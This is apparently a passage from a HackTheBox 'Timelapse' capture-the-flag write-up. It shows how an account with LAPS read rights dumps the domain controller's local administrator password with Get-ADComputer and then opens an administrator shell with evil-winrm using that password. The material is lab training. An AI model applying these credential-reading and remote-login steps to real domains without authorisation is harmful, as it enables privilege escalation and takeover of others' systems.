

#### Background

With LAPS, the DC manages the local administrator passwords for computers on the domain. It is common to create a group of users and give them permissions to read these passwords, allowing the trusted administrators access to all the local admin passwords.

I showed this before on the Insane box, [PivotAPI](https://0xdf.gitlab.io/2021/11/06/htb-pivotapi.html#get-laps-password). It’s always fun when steps from more difficult boxes make their way into easier-rated boxes.

#### Read Password

To read the LAPS password, I just need to use `Get-ADComputer` and specifically request the `ms-mcs-admpwd` property:

```
*Evil-WinRM* PS C:\Users\svc_deploy\Documents> Get-ADComputer DC01 -property 'ms-mcs-admpwd'


DistinguishedName : CN=DC01,OU=Domain Controllers,DC=timelapse,DC=htb
DNSHostName       : dc01.timelapse.htb
Enabled           : True
ms-mcs-admpwd     : uM[3va(s870g6Y]9i]6tMu{j
Name              : DC01
ObjectClass       : computer
ObjectGUID        : 6e10b102-6936-41aa-bb98-bed624c9b98f
SamAccountName    : DC01$
SID               : S-1-5-21-671920749-559770252-3318990721-1000
UserPrincipalName :
```

The local administrator password for this box is “uM[3va(s870g6Y]9i]6tMu{j”.

### Evil-WinRM

I’ll connect with `evil-winrm`:

```
oxdf@hacky$ evil-winrm -i timelapse.htb -S -u administrator -p 'uM[3va(s870g6Y]9i]6tMu{j'

Evil-WinRM shell v3.4

Warning: SSL enabled

Info: Establishing connection to remote endpoint

*Evil-WinRM* PS C:\Users\Administrator\Documents>
```